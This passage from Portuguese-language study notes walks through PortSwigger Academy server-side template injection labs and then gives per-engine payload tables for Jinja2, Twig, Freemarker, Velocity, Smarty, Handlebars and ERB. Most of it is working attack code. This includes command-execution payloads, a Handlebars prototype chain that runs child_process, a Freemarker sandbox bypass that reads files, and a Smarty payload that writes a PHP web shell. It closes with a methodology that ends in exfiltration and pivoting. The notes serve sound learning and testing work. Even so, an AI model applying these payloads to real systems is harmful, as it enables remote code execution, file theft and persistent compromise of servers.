${"freemarker.template.utility.Execute"?new()("rm /home/carlos/morale.txt")}
```

**Alternativa com classes Java:**
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("whoami")}
```

**Por que funciona:** `?new()` em Freemarker instancia classes Java. `Execute` é uma classe do Freemarker que executa comandos do sistema.

---

### Lab 4 — Server-side template injection in an unknown language with a documented exploit (Practitioner)

**Template Engine:** Handlebars (Node.js/JavaScript)
**Como identificar:** Injetar a fuzz string `${{<%[%'"}}%\` — o erro no response menciona "Handlebars".

**Passo 1 — Detectar o engine:**
```
?message=${{<%[%'"}}%\
```
Erro revela Handlebars.

**Passo 2 — Aplicar payload documentado (adaptado do repositório @Zombiehelp54):**

```
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

**Versão compacta (URL-encoded para o parâmetro `message`):**
```
wrtz{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
```

**Por que é complexo:** Handlebars tem sandbox que bloqueia acesso direto a `require`. O payload manipula protótipos de arrays para acessar o construtor de funções JavaScript e criar uma função que executa `require('child_process')`.

---

### Lab 5 — Server-side template injection with information disclosure via user-supplied objects (Practitioner)

**Template Engine:** Django (Python)
**Objetivo:** Vazar a `SECRET_KEY` do Django.

**Detecção:**
```
{{7*7}}
```

**Exploração — listar objetos disponíveis:**
```
{% debug %}
```
Retorna dicionário com todos os objetos e variáveis disponíveis no contexto.

**Extrair a chave secreta:**
```
{{settings.SECRET_KEY}}
```

**Por que funciona:** O objeto `settings` do Django contém toda a configuração da aplicação, incluindo `SECRET_KEY`. Com `DEBUG=True`, o objeto `settings` está disponível no contexto de template.

**Impacto da SECRET_KEY:** Permite forjar cookies de sessão, tokens CSRF e outros valores assinados pelo Django.

---

### Lab 6 — SSTI in a sandboxed environment (Practitioner)

**Template Engine:** Freemarker (Java) — com sandbox
**Objetivo:** Ler `/home/carlos/my_password.txt` sem acesso a `Execute` (bloqueado pelo sandbox).

**O que está bloqueado:** `?new()` com classes perigosas, `?api`, acesso direto a Runtime.

**Técnica — encadear reflexão Java através de objeto permitido:**

O objeto `product` está disponível e é uma instância de uma classe Java. Podemos navegar pela hierarquia de classes até chegar em funcionalidades de IO.

**Payload para leitura de arquivo:**
```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

**Resultado:** Sequência de números decimais (bytes ASCII). Converter com:
```python
# Python
bytes([105, 110, 116, 101, 114, 101, 115, 116]).decode()
```

**Cadeia de métodos:**
- `product.getClass()` → `java.lang.Class`
- `.getProtectionDomain()` → `java.security.ProtectionDomain`
- `.getCodeSource()` → `java.security.CodeSource`
- `.getLocation()` → `java.net.URL` (localização do JAR)
- `.toURI()` → `java.net.URI`
- `.resolve('/home/carlos/my_password.txt')` → novo URI com o caminho
- `.toURL().openStream()` → `java.io.InputStream`
- `.readAllBytes()` → `byte[]`
- `?join(" ")` → string com bytes separados por espaço

---

### Lab 7 — SSTI with a custom exploit (Expert)

**Template Engine:** Twig (PHP)
**Objetivo:** Deletar `/home/carlos/morale.txt` usando exploração encadeada de funcionalidades da aplicação.

**Contexto:** O campo de exibição de nome do autor aceita expressões Twig via parâmetro `blog-post-author-display`.

**Passo 1 — Confirmar Twig:**
```
blog-post-author-display=user.name}}{{7*7
```
Retorna `49` → Twig confirmado.

**Passo 2 — Enumerar propriedades do objeto `user`:**
```
blog-post-author-display=user.name}}{{user|join(',')
```

**Passo 3 — Explorar o método `setAvatar()` para LFI:**
```
blog-post-author-display=user.setAvatar('/etc/passwd','image/jpeg')
```
Requisitar a imagem de avatar agora retorna o conteúdo de `/etc/passwd`.

**Passo 4 — Ler o código fonte para descobrir métodos:**
```
blog-post-author-display=user.setAvatar('/home/carlos/User.php','image/jpeg')
```
Analisar o código PHP via histórico HTTP do Burp.

**Passo 5 — Usar o método `gdprDelete()` para deletar o arquivo:**
Primeiro apontar o avatar para o arquivo alvo:
```
blog-post-author-display=user.setAvatar('/home/carlos/morale.txt','image/jpeg')
```

Depois chamar `gdprDelete()` que deleta o arquivo apontado como avatar:
```
blog-post-author-display=user.gdprDelete()
```

**Por que funciona:** `gdprDelete()` deleta o arquivo associado ao avatar do usuário. Ao usar `setAvatar()` para apontar o "avatar" para um arquivo arbitrário, `gdprDelete()` deleta esse arquivo.

---

---

# 6. Tabela de Payloads SSTI por Engine

## Jinja2 (Python — Flask, Django com Jinja)

| Objetivo | Payload |
|----------|---------|
| Detecção | `{{7*7}}` → `49` |
| Detecção alternativa | `{{7*'7'}}` → `7777777` |
| Listar config | `{{config}}` |
| RCE simples (Flask) | `{{''.__class__.__mro__[1].__subclasses__()}}` |
| RCE via cycler | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| RCE via lipsum | `{{lipsum.__globals__['os'].popen('id').read()}}` |
| RCE via joiner | `{{joiner.__init__.__globals__.os.popen('id').read()}}` |
| RCE completo | `{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0]}}` |
| Ler arquivo | `{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}` |

**Nota:** Os índices de `__subclasses__()` variam entre versões Python. Use `cycler`, `lipsum`, `joiner` para payloads mais estáveis.

## Twig (PHP — Symfony, Craft CMS)

| Objetivo | Payload |
|----------|---------|
| Detecção | `{{7*7}}` → `49` |
| Detecção alternativa | `{{7*'7'}}` → `49` (diferencia de Jinja2) |
| Dump de variáveis | `{{dump(app)}}` |
| RCE via filter | `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` |
| RCE via Symfony | `{{app.request.server.all\|join(',')}}` |
| Ler arquivo | `{{source('/etc/passwd')}}` |
| RCE alternativo | `{{'id'\|filter('system')}}` |

## Freemarker (Java — Spring, JBoss)

| Objetivo | Payload |
|----------|---------|
| Detecção | `${7*7}` → `49` |
| RCE via Execute | `${"freemarker.template.utility.Execute"?new()("id")}` |
| RCE alternativo | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| RCE via JythonRuntime | `${"freemarker.template.utility.JythonRuntime"?new()}<#assign x=`import os; os.system('id')` > ` |
| Leitura de arquivo (sandbox bypass) | `${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(" ")}` |
| Dump de variáveis | `${.data_model}` |

## Velocity (Java — Apache, Confluence)

| Objetivo | Payload |
|----------|---------|
| Detecção | `#set($x=7*7)${x}` → `49` |
| Detecção v2 | `${7*7}` |
| RCE via ClassLoader | `#set($str=$class.inspect("java.lang.String"))#set($chr=$class.inspect("java.lang.Character"))#set($ex=$class.inspect("java.lang.Runtime").type.getMethod("exec","".class).invoke($class.inspect("java.lang.Runtime").type.getMethod("getRuntime").invoke(null),"id"))` |
| RCE simplificado | `#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("exec","".class).invoke($e.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")` |
| Ler arquivo | `#set($f=$instance.getClass().forName("java.io.FileReader"))` |

## Smarty (PHP — WordPress, Magento)

| Objetivo | Payload |
|----------|---------|
| Detecção | `{7*7}` → `49` |
| Detecção v2 | `{$smarty.version}` |
| RCE | `{php}echo shell_exec('id');{/php}` (Smarty < 3) |
| RCE moderno | `{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}` |
| Exec via modifier | `{'id'\|system}` |
| Info sistema | `{$smarty.template_object->smarty->getVersion()}` |

## Handlebars (Node.js — JavaScript)

| Objetivo | Payload |
|----------|---------|
| Detecção | `{{7*7}}` → erro ou `49` |
| Detecção de engine | `${{<%[%'"}}%\` → erro menciona "Handlebars" |
| RCE (exploit documentado) | Ver payload completo no Lab 4 acima |
| RCE alternativo | `{{#with "s" as \|string\|}}...{{this.push "return process.mainModule.require('child_process').execSync('id').toString();"}}...{{/with}}` |

**Nota:** Handlebars tem sandbox rigoroso. O RCE requer manipulação de protótipos para acessar `require`.

## ERB / Ruby (Ruby on Rails, Sinatra)

| Objetivo | Payload |
|----------|---------|
| Detecção | `<%= 7*7 %>` → `49` |
| RCE | `<%= system('id') %>` |
| RCE com output | `<%= \`id\` %>` |
| Ler arquivo | `<%= File.read('/etc/passwd') %>` |
| Listar diretório | `<%= Dir.entries('/') %>` |
| RCE via IO | `<%= IO.popen('id').readlines() %>` |

## Tabela Comparativa de Detecção Rápida

| Payload | Jinja2 | Twig | Freemarker | Velocity | Smarty | Handlebars | ERB |
|---------|--------|------|------------|----------|--------|------------|-----|
| `{{7*7}}` | 49 | 49 | texto literal | texto literal | texto literal | 49/erro | texto literal |
| `${7*7}` | texto literal | texto literal | 49 | 49 | texto literal | texto literal | texto literal |
| `<%= 7*7 %>` | texto literal | texto literal | texto literal | texto literal | texto literal | texto literal | 49 |
| `{7*7}` | texto literal | texto literal | texto literal | texto literal | 49 | texto literal | texto literal |
| `{{7*'7'}}` | 7777777 | 49 | texto/erro | texto literal | texto literal | 49/erro | texto literal |
| `#{7*7}` | texto literal | texto literal | texto literal | texto literal | texto literal | texto literal | 49 (Ruby) |

---

## Metodologia Geral de Exploração SSTI

```
1. DETECTAR
   └── Injetar fuzz string: ${{<%[%'"}}%\
       └── Procurar erros ou comportamento anômalo

2. IDENTIFICAR
   └── Testar payloads matemáticos por engine
       └── Analisar resultado e mensagens de erro
           └── Confirmar engine pela tabela acima

3. EXPLORAR AMBIENTE
   └── Listar variáveis disponíveis no contexto
   └── Verificar objetos com acesso a classes/módulos
   └── Verificar qual sandbox está ativo

4. ESCALAR
   └── Se sem sandbox: usar RCE direto
   └── Se com sandbox: técnicas de bypass (reflexão, protótipo, etc.)

5. EXFILTRAR / EXECUTAR
   └── Ler arquivos sensíveis
   └── Executar comandos para aprofundar acesso
   └── Pivotar para outros sistemas
```

---

## Referências

- [PortSwigger — XXE](https://portswigger.net/web-security/xxe)
- [PortSwigger — SSRF](https://portswigger.net/web-security/ssrf)
- [PortSwigger — OS Command Injection](https://portswigger.net/web-security/os-command-injection)
- [PortSwigger — Path Traversal](https://portswigger.net/web-security/file-path-traversal)
- [PortSwigger — SSTI](https://portswigger.net/web-security/server-side-template-injection)
- [PayloadsAllTheThings — SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [PortSwigger Research — SSTI](https://portswigger.net/research/server-side-template-injection)
- [Walkthrough XXE Labs](https://yashfren.github.io/posts/XXE_PortswiggerLabs_Walkthrough/)
- [Walkthrough OS Command Injection Labs](https://yashfren.github.io/posts/OSCommandInjection_PortswiggerLabs_Walkthrough/)
- [Walkthrough Path Traversal Labs](https://yashfren.github.io/posts/PathTraversal_PortswiggerLabs_Walkthrough/)
- [SSRF OffsecNotes](https://cel1s0.gitbook.io/offsec-notes/portswigger-academy/server-side-topics/server-side-request-forgery-ssrf)
- [SSTI Scomurr Blog](https://sc.scomurr.com/ssti-basic-server-side-template-injection/)
